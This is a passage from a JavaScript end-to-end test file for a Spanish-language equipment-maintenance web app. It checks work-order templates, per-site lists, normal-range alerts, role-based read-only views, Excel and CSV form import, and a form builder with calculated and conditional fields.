      // Plantilla de orden.
      cfgMostrarSubTab('plantillas'); await espera(50);
      cfgNuevaPlantilla();
      valor('cfgPlaNombre', 'Lubricación de rodamientos'); valor('cfgPlaTipo', 'Lubricación'); valor('cfgPlaPrioridad', 'Alta');
      valor('cfgPlaTarea0', 'Limpiar graseras');
      cfgAgregarTarea(); valor('cfgPlaTarea1', 'Aplicar grasa <b>SKF</b> LGHP 2');
      const eq = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos)[0];
      const cb = document.querySelector(`#cfgEquipos input[value="${CSS.escape(eq)}"]`); cb.checked = true; cb.dispatchEvent(new Event('change'));
      valor('cfgPlaObs', 'Usar guantes');
      await cfgGuardarEdicion(); await espera(50);
      out.tablaPlantillas = document.getElementById('cfgPlantillas').textContent.replace(/\s+/g, ' ');
      const pl = _cfgPlantillas('soacha')[0];
      // Nueva orden: se elige arriba y llena el formulario.
      await showPanel('nueva'); await espera(100);
      out.selector = { visible: !document.getElementById('f_plantillaWrap').hidden, opciones: [...document.getElementById('f_plantilla').options].map(o => o.textContent) };
      document.getElementById('f_descripcion').value = '';
      valor('f_plantilla', pl.Id); await espera(100);
      out.orden = { descripcion: document.getElementById('f_descripcion').value, tipo: document.getElementById('f_tipo').value, prioridad: document.getElementById('f_prioridad').value,
        obs: document.getElementById('f_observaciones').value, equipo: document.getElementById('f_equipo').value, eq,
        tareas: [...document.querySelectorAll('#tbody_tareas tr')].map(tr => tr.querySelector('input[type="text"]').value), negrita: !!document.querySelector('#tbody_tareas b') };
      out.preguntasAntes = preguntas;
      valor('f_plantilla', pl.Id); await espera(100);
      out.preguntaSiHayAlgo = preguntas === out.preguntasAntes + 1;
      // Otra sede: ni la plantilla ni los tipos agregados.
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      await cargarConfiguracion(); await espera(100);
      out.otraSede = { selector: document.getElementById('f_plantillaWrap').hidden, fTipo: opciones('f_tipo') };
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      await cargarConfiguracion(); await espera(100);
      out.vuelve = { selector: !document.getElementById('f_plantillaWrap').hidden, fTipo: opciones('f_tipo') };
      return out;
    });
    check('Listas: los tipos de orden del sistema no se tocan; uno repetido no entra; los agregados salen al crear, al editar, en los filtros y en el Dashboard',
      r.listas.join(' | ') === 'Tipos de orden de trabajo | Unidades del inventario | Documentos de entrada al inventario' && /ya está en la lista/.test(r.repetido)
      && r.fTipo === 'Preventivo,Correctivo,Predictivo,Mejora,Lubricación,Inspección' && r.eTipo === r.fTipo && r.filtro === r.fTipo
      && r.dash === 'Preventivo,Correctivo,Predictivo,Mejora,Lubricación,Inspección', r);
    check('Listas: un valor publicado se archiva (no se borra): sale de "crear", sigue al editar una orden vieja',
      r.botonQuitar === 'Archivar' && r.fTipo2 === 'Preventivo,Correctivo,Predictivo,Mejora,Lubricación' && r.eTipo2 === 'Preventivo,Correctivo,Predictivo,Mejora,Lubricación,Inspección'
      && r.cambios.join(' ') === 'Se archivan: Inspección.', { boton: r.botonQuitar, fTipo2: r.fTipo2, eTipo2: r.eTipo2, cambios: r.cambios });
    check('Plantillas: una plantilla llena Nueva orden (descripción, tipo, prioridad, observaciones, tareas y su único equipo), y pregunta si ya había algo escrito',
      /Lubricación de rodamientos/.test(r.tablaPlantillas) && r.selector.visible && r.selector.opciones.some(t => t.startsWith('Lubricación de rodamientos'))
      && r.orden.descripcion === 'Lubricación de rodamientos' && r.orden.tipo === 'Lubricación' && r.orden.prioridad === 'Alta' && r.orden.obs === 'Usar guantes'
      && r.orden.equipo === r.orden.eq && r.orden.tareas.join(' | ') === 'Limpiar graseras | Aplicar grasa <b>SKF</b> LGHP 2' && !r.orden.negrita
      && r.preguntasAntes === 0 && r.preguntaSiHayAlgo, { tabla: r.tablaPlantillas, selector: r.selector, orden: r.orden, preguntas: [r.preguntasAntes, r.preguntaSiHayAlgo] });
    check('Listas y plantillas son de la sede: en otra no salen, y al volver sí',
      r.otraSede.selector === true && r.otraSede.fTipo === 'Preventivo,Correctivo,Predictivo,Mejora' && r.vuelve.selector && /Lubricación/.test(r.vuelve.fTipo), { otra: r.otraSede, vuelve: r.vuelve });
    check('Listas y plantillas: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Rangos normales y alertas: una variable con su rango normal se marca
    // al salirse (pregunta antes de guardar, rojo en el documento, líneas en
    // Variables); una alerta se arma sobre ella y la lectura que la cumple lo
    // dice; el enlace del correo abre la orden ya llena.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      const preguntas = []; let responder = false; window.confirmarAccion = async o => { preguntas.push(o); return responder; }; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const out = {};
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); valor('cfgPesLabel', 'Torres'); await cfgGuardarEdicion(); await espera(50);
      const clave = _cfgClavePestana(_cfgActivos('soacha', 'pestana')[0]);
      cfgNuevoFormato(clave); valor('cfgForTitulo', 'Torre Evapco');
      const eq = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos)[0];
      const cb = document.querySelector(`#cfgEquipos input[value="${CSS.escape(eq)}"]`); cb.checked = true; cb.dispatchEvent(new Event('change'));
      cfgAgregarCampo(); valor('cfgC2_label', 'Temperatura de agua'); valor('cfgC2_unidad', '°C');
      valor('cfgC2_min', '30'); valor('cfgC2_max', '10');
      await cfgGuardarEdicion(); out.rangoAlReves = document.getElementById('cfgEditorMsg').textContent;
      valor('cfgC2_min', '10'); valor('cfgC2_max', '30,5');
      out.vistaPrevia = document.getElementById('cfgVistaPrevia').textContent.replace(/\s+/g, ' ');
      await cfgGuardarEdicion(); await espera(50);
      const formato = _cfgActivos('soacha', 'formato')[0];
      const cTemp = formato.Datos.campos[2].col;
      out.rango = { min: formato.Datos.campos[2].min, max: formato.Datos.campos[2].max };
      // Alerta sobre la temperatura (trae su rango normal ya puesto).
      cfgMostrarSubTab('alertas'); await espera(50);
      cfgNuevaAlerta(); valor('cfgAleNombre', 'Temperatura de torre');
      valor('cfgAleVariable', cTemp);
      out.alertaPrellenada = { condicion: document.getElementById('cfgAleCondicion').value, min: document.getElementById('cfgAleMin').value, max: document.getElementById('cfgAleMax').value };
      valor('cfgAleCorreos', 'jefe@solucionaire.com, mal-correo');
      await cfgGuardarEdicion(); out.correoMalo = document.getElementById('cfgEditorMsg').textContent;
      valor('cfgAleCorreos', 'jefe@solucionaire.com'); valor('cfgAleHoras', '6');
      await cfgGuardarEdicion(); await espera(50);
      out.tablaAlertas = document.getElementById('cfgAlertas').textContent.replace(/\s+/g, ' ');
      // Reportes: un valor fuera de lo normal pregunta; al guardarlo dice que avisa.
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab(clave); await espera(300);
      valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
      valor(clave + '_equipo', eq); await espera(30);
      out.ayuda = document.getElementById(clave + '_campos').textContent.includes('Normal: 10 - 30.5');
      valor(`${clave}_${formato.Datos.campos[0].col}`, 'Operando');
      document.getElementById(`${clave}_${cTemp}`).value = '42';
      responder = false; await guardarLecturaFormato(clave); await espera(50);
      out.pregunta = preguntas.length ? preguntas[0].texto : ''; out.noGuardo = !(_lecturasFormato[clave] || []).length;
      responder = true; await guardarLecturaFormato(clave); await espera(100);
      out.msg = document.getElementById(clave + '_msg').textContent;
      out.documento = _htmlDocumentoLecturaFormato(_pestanaFormato(clave), _lecturasFormato[clave][0], false);
      // Variables: el rango normal se dibuja.
      const ap = _apartadosVariablesDe('soacha').find(a => a.key === clave);
      const campoVar = ap.fuentes[0].campos(eq).find(c => c.col === cTemp);
      out.rangoVariables = _variablesParsearRango(campoVar.hint);
      // El enlace del correo de la alerta abre la orden llena.
      location.hash = '#/nueva?sede=soacha&equipo=' + encodeURIComponent(eq) + '&aviso=' + encodeURIComponent('Temperatura de torre')
        + '&descripcion=' + encodeURIComponent('Temperatura de torre — ' + eq) + '&detalle=' + encodeURIComponent('Temperatura de agua 42 °C')
        + '&prioridad=Urgente&lectura=LTO-0001&fecha=2026-12-03';
      _irARuta(location.hash.slice(2)); await espera(300);
      out.orden = { descripcion: document.getElementById('f_descripcion').value, prioridad: document.getElementById('f_prioridad').value, tipo: document.getElementById('f_tipo').value,
        equipo: document.getElementById('f_equipo').value, obs: document.getElementById('f_observaciones').value,
        tareas: [...document.querySelectorAll('#tbody_tareas tr')].map(tr => tr.querySelector('input[type="text"]').value).filter(Boolean) };
      out.eq = eq;
      return out;
    });
    check('Rangos: el rango normal va de menor a mayor y acepta coma; sale en la ayuda del campo y en la vista previa',
      /de menor a mayor/.test(r.rangoAlReves) && r.rango.min === 10 && r.rango.max === 30.5 && /Normal: 10 - 30\.5/.test(r.vistaPrevia) && r.ayuda, r);
    check('Rangos: un valor fuera de lo normal pregunta antes de guardar (con lo normal) y no se guarda si se cancela; guardado, sale en rojo y en Variables',
      /Temperatura de agua \[°C\]: 42 \(normal 10 – 30\.5\)/.test(r.pregunta) && r.noGuardo && /1 valor quedó fuera de lo normal/.test(r.msg)
      && /color:var\(--estado-peligro-tx\)" title="Fuera de lo normal \(10 – 30\.5\)">42</.test(r.documento) && r.rangoVariables && r.rangoVariables.min === 10 && r.rangoVariables.max === 30.5,
      { pregunta: r.pregunta, noGuardo: r.noGuardo, msg: r.msg, rangoVariables: r.rangoVariables });
    check('Alertas: al elegir una variable con rango normal, la alerta lo trae puesto; los correos se revisan; la lectura que la cumple lo dice',
      r.alertaPrellenada.condicion === 'fuera' && r.alertaPrellenada.min === '10' && r.alertaPrellenada.max === '30.5' && /Revisa estos correos: mal-correo/.test(r.correoMalo)
      && /Temperatura de torre/.test(r.tablaAlertas) && /Fuera del rango 10 - 30\.5 °C/.test(r.tablaAlertas) && /No se repite antes de 6 h/.test(r.tablaAlertas)
      && /Se avisa por correo: Temperatura de torre\./.test(r.msg), { pre: r.alertaPrellenada, malo: r.correoMalo, tabla: r.tablaAlertas, msg: r.msg });
    check('Alertas: el enlace del correo abre Nueva orden con el equipo, la descripción, la prioridad, lo que marcó la lectura y la tarea de revisarlo',
      r.orden.descripcion === 'Temperatura de torre — ' + r.eq && r.orden.prioridad === 'Urgente' && r.orden.tipo === 'Correctivo' && r.orden.equipo === r.eq
      && r.orden.obs === 'Alerta "Temperatura de torre": Temperatura de agua 42 °C en la lectura LTO-0001 del 03/12/2026.'
      && r.orden.tareas.join() === 'Revisar Temperatura de agua 42 °C en ' + r.eq, r.orden);
    check('Rangos y alertas: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // El editor ve lo no delicado del admin en solo lectura (Dashboard,
    // Equipos y técnicos, configuración de informes del Plan) y arma un
    // formato desde un Excel o un CSV (ficha o lecturas exportadas).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ficha = xlsxDePrueba([
      ['Nombre de lista de sharepoint', '', 'FORMATO PARA', 'CA1/CA2/XX9'],
      ['LECT_TORRES'],
      ['', 'Columna', 'Tipo', 'OPCIONES', 'Requerida'],
      ['', 'IDEJECUCION', 'Búsqueda'],
      ['', 'Fecha', 'Fecha y hora'],
      ['', 'Equipo', 'Una línea de texto', 'CA1/CA2/XX9'],
      ['', 'TecnicoFinalizacion', 'Una línea de texto'],
      ['', 'PRESION SISTEMA (psi)', 'Número', '', 'Sí'],
      ['', 'TEMP DE ACEITE [°C]', 'Número'],
      ['', 'NivelAceite', 'Elección', 'Alto/Medio/Bajo'],
      ['', 'Ventilador', 'Elección'],
      ['', 'Purga automática', 'Sí/No'],
    ]).toString('base64');
    const arrancadores = xlsxDePrueba([
      ['Columna (hacer clic para editar)', 'Tipo', 'Requerida'],
      ['CA1 - Amperaje L1', 'Número'], ['CA1 - Voltaje L1-L2', 'Número'], ['IDEJECUCION', 'Búsqueda'],
      ['CA2 - Amperaje L1', 'Número'], ['CA2 - Voltaje L1-L2', 'Número'],
      ['CA4 - Amperaje L1', 'Número'], ['CA4 - Voltaje L1-L2', 'Número'],
    ]).toString('base64');
    const csv = 'ID;Fecha;Equipo;Presión de agua [psi];Estado ventilador;Comentario\n1;2026-11-01;CB1;41,5;Encendido;ok\n2;2026-11-02;CB1;40;Encendido;revisar\n3;2026-11-03;CB2;39;Apagado;sin novedad\n';
    const r = await p.evaluate(async ({ ficha, arrancadores, csv }) => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true;
      const como = (rol, nombre) => { usuarioRol = rol; currentUser = { name: nombre, email: nombre, initials: 'XX' }; _aplicarRolUI(); renderSidebarOperaciones(); };
      const visible = el => !!el && getComputedStyle(el).display !== 'none';
      const subir = async (b64, nombre, tipo) => {
        const bytes = typeof b64 === 'string' && tipo !== 'text/csv' ? Uint8Array.from(atob(b64), c => c.charCodeAt(0)) : new TextEncoder().encode(b64);
        const dt = new DataTransfer(); dt.items.add(new File([bytes], nombre, { type: tipo }));
        const input = document.querySelector('#cfgFormatos input[type="file"]');
        input.files = dt.files; input.dispatchEvent(new Event('change')); await espera(400);
      };
      const out = {};
      // ── Solo lectura de lo del admin (Zipaquirá: tiene la configuración de informes del Plan) ──
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      const menu = () => [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="showPanel"]')].map(x => x.textContent.trim().replace(/\s+/g, ' '));
      como('operario', 'Oscar Operario');
      out.operario = { menu: menu().filter(t => /Dashboard|Nueva Orden/.test(t)), tabDash: visible(document.querySelector('.nav-tab[data-onclick="showPanel(\'dashboard\')"]')),
        opcionAgregar: !!document.querySelector('#histSelectorVista option[value="agregar"]'), tabPlan: visible(document.querySelector('[data-pmtab="configinformes"]')) };
      como('editor', 'Eva Editora');
      out.editor = { menu: menu().filter(t => /Dashboard|Nueva Orden/.test(t)), tabDash: visible(document.querySelector('.nav-tab[data-onclick="showPanel(\'dashboard\')"]')),
        tabNueva: visible(document.querySelector('.nav-tab[data-onclick="showPanel(\'nueva\')"]')),
        opcionAgregar: !!document.querySelector('#histSelectorVista option[value="agregar"]'), tabPlan: visible(document.querySelector('[data-pmtab="configinformes"]')) };
      await showPanel('dashboard'); await espera(200);
      out.editor.abreDash = document.getElementById('panel-dashboard').classList.contains('active');
      await showPanel('nueva'); out.editor.abreNueva = document.getElementById('panel-nueva').classList.contains('active');
      await showPanel('historico'); await espera(200);
      const sel = document.getElementById('histSelectorVista'); sel.value = 'agregar'; histCambiarVista(); await espera(100);
      const cont = document.getElementById('eqAgrContenido');
      out.editor.equipos = { aviso: /Solo lectura/.test(cont.textContent), formulario: !!cont.querySelector('#eqAgrTipo, #tecOpNombre'), quitar: [...cont.querySelectorAll('button')].filter(b => /Quitar/.test(b.textContent)).length,
        tecnicos: tecnicosDeOperacion('zipaquira').length > 0 && cont.textContent.includes(tecnicosDeOperacion('zipaquira')[0]) };
      abrirPlanMantenimiento('zipaquira'); await espera(200);
      pmMostrarSubTab('configinformes'); await espera(500);
      const hb = document.getElementById('pmHoraBaseContenido'), act = document.getElementById('pmActividadesContenido');
      out.editor.plan = { aviso: /Solo lectura/.test(hb.textContent) && /Solo lectura/.test(act.textContent),
        camposHabilitados: [...hb.querySelectorAll('input'), ...act.querySelectorAll('input, textarea')].filter(x => !x.disabled).length,
        campos: hb.querySelectorAll('input').length, botones: [...hb.querySelectorAll('button'), ...act.querySelectorAll('button')].filter(visible).length,
        filtros: !document.getElementById('pmActFrecuencia').disabled && !document.getElementById('pmActTipo').disabled };
      como('admin', 'Ana Admin');
      await showPanel('historico'); await espera(100);
      document.getElementById('histSelectorVista').value = 'agregar'; histCambiarVista(); await espera(100);
      out.admin = { formulario: !!document.querySelector('#eqAgrContenido #eqAgrTipo'), quitar: [...document.querySelectorAll('#eqAgrContenido button')].some(b => /Quitar/.test(b.textContent)) };
      pmMostrarSubTab('configinformes'); await espera(400);
      out.admin.planBotones = [...document.querySelectorAll('#pmHoraBaseContenido button')].filter(visible).length;
      // ── Formato desde Excel (Soacha) ──
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); document.getElementById('cfgPesLabel').value = 'Torres'; document.getElementById('cfgPesLabel').dispatchEvent(new Event('change'));
      await cfgGuardarEdicion(); await espera(50);
      como('editor', 'Eva Editora');
      await showPanel('configuracion'); await espera(100);
      out.botonExcel = !!document.querySelector('#cfgFormatos .cfg-subir input[type="file"]');
      await subir(ficha, 'Lectura de torres.xlsx', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet');
      const e1 = _cfgEdicion;
      out.ficha = { titulo: e1.datos.titulo, equipos: e1.datos.equipos.join(','), sinSede: e1.origen.sinSede.join(','), modo: e1.origen.modo,
        campos: e1.datos.campos.map(c => c.label + ':' + c.tipo + (c.unidad ? '[' + c.unidad + ']' : '') + (c.opciones.length ? '(' + c.opciones.join('/') + ')' : '') + (c.requerido ? '*' : '')).join(' | '),
        avisos: e1.origen.avisos.join(' '), banner: document.querySelector('.cfg-origen')?.textContent.replace(/\s+/g, ' ') || '' };
      document.getElementById('cfgMotivo').value = 'Formato de la lista de SharePoint';
      await cfgGuardarEdicion(); await espera(50);
      out.propuesta = avisos.pop();
      const prop = _cfgPendientes('soacha').find(x => x.Tipo === 'formato');
      out.colsPropuesta = prop ? prop.Datos.campos.map(c => c.col) : [];
      // Variables por equipo: se juntan.
      await subir(arrancadores, 'Arrancadores.xlsx', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet');
      out.arr = { campos: _cfgEdicion.datos.campos.map(c => c.label).join(' | '), equipos: _cfgEdicion.datos.equipos.join(','), sinSede: _cfgEdicion.origen.sinSede.join(',') };
      cfgCancelarEdicion();
      // CSV de lecturas exportadas: el tipo sale de los valores.
      await subir(csv, 'torres.csv', 'text/csv');
      out.csv = { modo: _cfgEdicion.origen.modo, campos: _cfgEdicion.datos.campos.map(c => c.label + ':' + c.tipo + (c.unidad ? '[' + c.unidad + ']' : '') + (c.opciones.length ? '(' + c.opciones.join('/') + ')' : '')).join(' | '),
        equipos: _cfgEdicion.datos.equipos.join(',') };
      cfgCancelarEdicion();
      // Un archivo con varias hojas pide elegir; uno sin variables lo dice.
      _cfgImportacion = { archivo: 'Libro1.xlsx', hojas: [{ nombre: 'A', r: _cfgAnalizarHojaFormato({ nombre: 'A', filas: [['Variable', 'Tipo'], ['Presión', 'Número']] }) },
        { nombre: 'B', r: _cfgAnalizarHojaFormato({ nombre: 'B', filas: [['Variable', 'Tipo'], ['Temperatura', 'Número']] }) }] };
      renderCfgFormatos();
      out.elegir = [...document.querySelectorAll('#cfgFormatos tbody tr')].length;
      cfgUsarHojaExcel(1); out.elegida = _cfgEdicion.datos.campos.map(c => c.label).join(',');
      cfgCancelarEdicion();
      await subir('hola', 'vacio.csv', 'text/csv'); out.vacio = avisos.pop();
      return out;
    }, { ficha, arrancadores, csv });
    check('Editor: ve el Dashboard, "Equipos y técnicos" y la configuración de informes del Plan (el operario no); Nueva orden no',
      r.operario.menu.length === 0 && !r.operario.tabDash && !r.operario.opcionAgregar && !r.operario.tabPlan
      && r.editor.menu.join() === 'Dashboard' && r.editor.tabDash && !r.editor.tabNueva && r.editor.opcionAgregar && r.editor.tabPlan && r.editor.abreDash && !r.editor.abreNueva,
      { operario: r.operario, editor: r.editor });
    check('Editor: "Equipos y técnicos" y la configuración del Plan en solo lectura (sin formularios, sin "Quitar", campos deshabilitados, sin botones; los filtros sí sirven); el admin sigue con todo',
      r.editor.equipos.aviso && !r.editor.equipos.formulario && r.editor.equipos.quitar === 0 && r.editor.equipos.tecnicos
      && r.editor.plan.aviso && r.editor.plan.campos > 0 && r.editor.plan.camposHabilitados === 0 && r.editor.plan.botones === 0 && r.editor.plan.filtros
      && r.admin.formulario && r.admin.quitar && r.admin.planBotones === 1, { equipos: r.editor.equipos, plan: r.editor.plan, admin: r.admin });
    check('Formato desde Excel: una ficha (como las listas de SharePoint) se vuelve variables con su tipo, unidad, opciones y obligatoria; salta fecha, ID, equipo y técnico; busca los equipos en la sede',
      r.botonExcel && r.ficha.modo === 'ficha' && r.ficha.titulo === 'Lectura de torres' && r.ficha.equipos === 'CA1,CA2' && r.ficha.sinSede === 'XX9'
      && r.ficha.campos === 'Estado del equipo:estado* | PRESION SISTEMA:numero[psi]* | TEMP DE ACEITE:numero[°C] | NivelAceite:lista(Alto/Medio/Bajo) | Ventilador:texto | Purga automática:sino | Observaciones:texto'
      && /lista sin opciones/.test(r.ficha.avisos) && /Armado desde Lectura de torres\.xlsx/.test(r.ficha.banner) && /XX9/.test(r.ficha.banner),
      r.ficha);
    check('Formato desde Excel: el editor lo envía como propuesta y cada variable recibe su columna',
      /propuesta PR-0001/.test(r.propuesta) && r.colsPropuesta.length === 7 && r.colsPropuesta.every(c => /^C[a-z0-9]{4}[A-Z]/.test(c)) && r.colsPropuesta.some(c => /PRESIONSISTEMA$/.test(c)),
      { propuesta: r.propuesta, cols: r.colsPropuesta });
    check('Formato desde Excel: "CA1 - Amperaje L1", "CA2 - …" se juntan (las variables una vez, los equipos aparte); un CSV de lecturas saca el tipo de los valores; varias hojas piden elegir; sin variables lo dice',
      r.arr.campos === 'Estado del equipo | Amperaje L1 | Voltaje L1-L2 | Observaciones' && r.arr.equipos === 'CA1,CA2' && r.arr.sinSede === 'CA4'
      && r.csv.modo === 'lecturas' && r.csv.campos === 'Estado del equipo:estado | Presión de agua:numero[psi] | Estado ventilador:lista(Encendido/Apagado) | Comentario:texto' && r.csv.equipos === 'CB1,CB2'
      && r.elegir === 2 && r.elegida === 'Estado del equipo,Temperatura,Observaciones' && /No encontré variables/.test(r.vacio),
      { arr: r.arr, csv: r.csv, elegir: r.elegir, elegida: r.elegida, vacio: r.vacio });
    check('Editor y formato desde Excel: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Formularios profesionales: biblioteca de variables, límites duros,
    // decimales, contra la lectura anterior (no baja / cambio grande),
    // variables con condición, cálculos, arrastrar para ordenar y la vista
    // previa que se puede probar.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.soacha.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.texto || ''); return true; }; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const marcar = (sel, si = true) => { const el = document.querySelector(sel); el.checked = si; el.dispatchEvent(new Event('change')); };
      const indice = etiqueta => _cfgEdicion.datos.campos.findIndex(c => c.label === etiqueta);
      const out = {};
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); valor('cfgPesLabel', 'Compresores'); await cfgGuardarEdicion(); await espera(50);
      // Biblioteca: una variable estándar.
      cfgMostrarSubTab('biblioteca'); await espera(50);
      cfgNuevaVariable();
      valor('cfgC0_label', 'Presión de descarga'); valor('cfgC0_unidad', 'psi'); valor('cfgC0_min', '90'); valor('cfgC0_max', '120');
      document.querySelector('#cfgBiblioteca .cfg-avanzado').open = true;
      valor('cfgC0_minDuro', '0'); valor('cfgC0_maxDuro', '300'); valor('cfgC0_decimales', '1'); valor('cfgC0_ayuda', 'En el manómetro de la descarga, con el equipo en carga');
      out.sinCalculoEnBiblioteca = ![...document.getElementById('cfgC0_tipo').options].some(o => o.value === 'calculado');
      await cfgGuardarEdicion(); await espera(50);
      const lib = _cfgActivos('soacha', 'variable')[0];
      out.biblioteca = lib && { nombre: lib.Nombre, decimales: lib.Datos.decimales, limites: [lib.Datos.minDuro, lib.Datos.maxDuro], ayuda: lib.Datos.ayuda };
      out.tablaBiblioteca = document.getElementById('cfgBiblioteca').textContent.replace(/\s+/g, ' ');
      // Formato: desde la biblioteca, un número, un contador, un cálculo y una condición.
      cfgMostrarSubTab('formatos'); await espera(50);
      const clave = _cfgClavePestana(_cfgActivos('soacha', 'pestana')[0]);
      cfgNuevoFormato(clave); valor('cfgForTitulo', 'Compresor Atlas');
      const eq = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos)[0];
      marcar(`#cfgEquipos input[value="${CSS.escape(eq)}"]`);
      cfgAgregarDesdeBiblioteca(lib.Id);
      cfgAgregarCampo(); let n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Presión de succión'); valor(`cfgC${n}_unidad`, 'psi');
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Contador de arranques'); document.querySelector(`[data-campo="${n}"] .cfg-avanzado`).open = true;
      marcar(`[data-campo="${n}"] .cfg-avanzado input[type="checkbox"]`); valor(`cfgC${n}_salto`, '50'); valor(`cfgC${n}_decimales`, '0');
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_tipo`, 'calculado'); valor(`cfgC${n}_label`, 'Diferencia de presión'); valor(`cfgC${n}_unidad`, 'psi');
      out.opcionesCalculo = [...document.getElementById(`cfgC${n}_a`).options].map(o => o.textContent).filter(t => t !== 'Elegir…');
      valor(`cfgC${n}_op`, 'resta'); valor(`cfgC${n}_a`, _cfgEdicion.datos.campos[indice('Presión de descarga')].uid); valor(`cfgC${n}_b`, _cfgEdicion.datos.campos[indice('Presión de succión')].uid);
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_tipo`, 'texto'); valor(`cfgC${n}_label`, 'Motivo de la parada'); marcar(`[data-campo="${n}"] .cfg-campo-pie input[type="checkbox"]`);
      document.querySelector(`[data-campo="${n}"] .cfg-avanzado`).open = true;
      valor(`cfgC${n}_si`, _cfgEdicion.datos.campos[indice('Estado del equipo')].uid);
      await cfgGuardarEdicion(); out.sinValoresCondicion = document.getElementById('cfgEditorMsg').textContent;
      marcar(`[data-campo="${n}"] .cfg-si-valores input[value="No operando"]`);
      // Arrastrar "Observaciones" al final (soltándola sobre el último).
      const lista = document.querySelector('#cfgFormatos .cfg-campos');
      const iObs = indice('Observaciones');
      const asa = lista.querySelector(`[data-campo="${iObs}"] .cfg-arrastre`);
      const destino = lista.querySelector(`[data-campo="${_cfgEdicion.datos.campos.length - 1}"]`);
      const dt = new DataTransfer();
      asa.dispatchEvent(new DragEvent('dragstart', { bubbles: true, dataTransfer: dt }));
      destino.dispatchEvent(new DragEvent('dragover', { bubbles: true, cancelable: true, dataTransfer: dt }));
      destino.dispatchEvent(new DragEvent('drop', { bubbles: true, cancelable: true, dataTransfer: dt }));
      await espera(50);
      out.orden = _cfgEdicion.datos.campos.map(c => c.label);
      // Vista previa: se puede probar (condición y cálculo).
      const vp = document.getElementById('cfgVistaPrevia');
      const vpCampo = etq => [...vp.querySelectorAll('[data-campo-col]')].find(x => x.querySelector('label').textContent.startsWith(etq));
      out.vpMotivoAntes = vpCampo('Motivo de la parada').hidden;
      const vpEstado = vpCampo('Estado del equipo').querySelector('select'); vpEstado.value = 'No operando'; vpEstado.dispatchEvent(new Event('change', { bubbles: true }));
      out.vpMotivoDespues = vpCampo('Motivo de la parada').hidden;
      const vpIn = etq => vpCampo(etq).querySelector('input');
      vpIn('Presión de descarga').value = '110'; vpIn('Presión de descarga').dispatchEvent(new Event('input', { bubbles: true }));
      vpIn('Presión de succión').value = '35.5'; vpIn('Presión de succión').dispatchEvent(new Event('input', { bubbles: true }));
      out.vpCalculo = vpIn('Diferencia de presión').value;
      out.vpAyuda = vpCampo('Presión de descarga').textContent.includes('En el manómetro de la descarga');
      cfgVistaComo(true); out.vpCelular = document.getElementById('cfgVistaPrevia').classList.contains('cfg-vp-celular');
      await cfgGuardarEdicion(); await espera(50);
      const f = _cfgActivos('soacha', 'formato')[0];
      const col = etq => f.Datos.campos.find(c => c.label === etq).col;
      out.publicado = f && { motivoSi: f.Datos.campos.find(c => c.label === 'Motivo de la parada').mostrarSi, estadoCol: col('Estado del equipo'),
        formula: f.Datos.campos.find(c => c.label === 'Diferencia de presión').formula, descarga: col('Presión de descarga'), succion: col('Presión de succión'),
        ref: f.Datos.campos.find(c => c.label === 'Presión de descarga').ref === lib.Id, sinUid: f.Datos.campos.every(c => !('uid' in c)) };
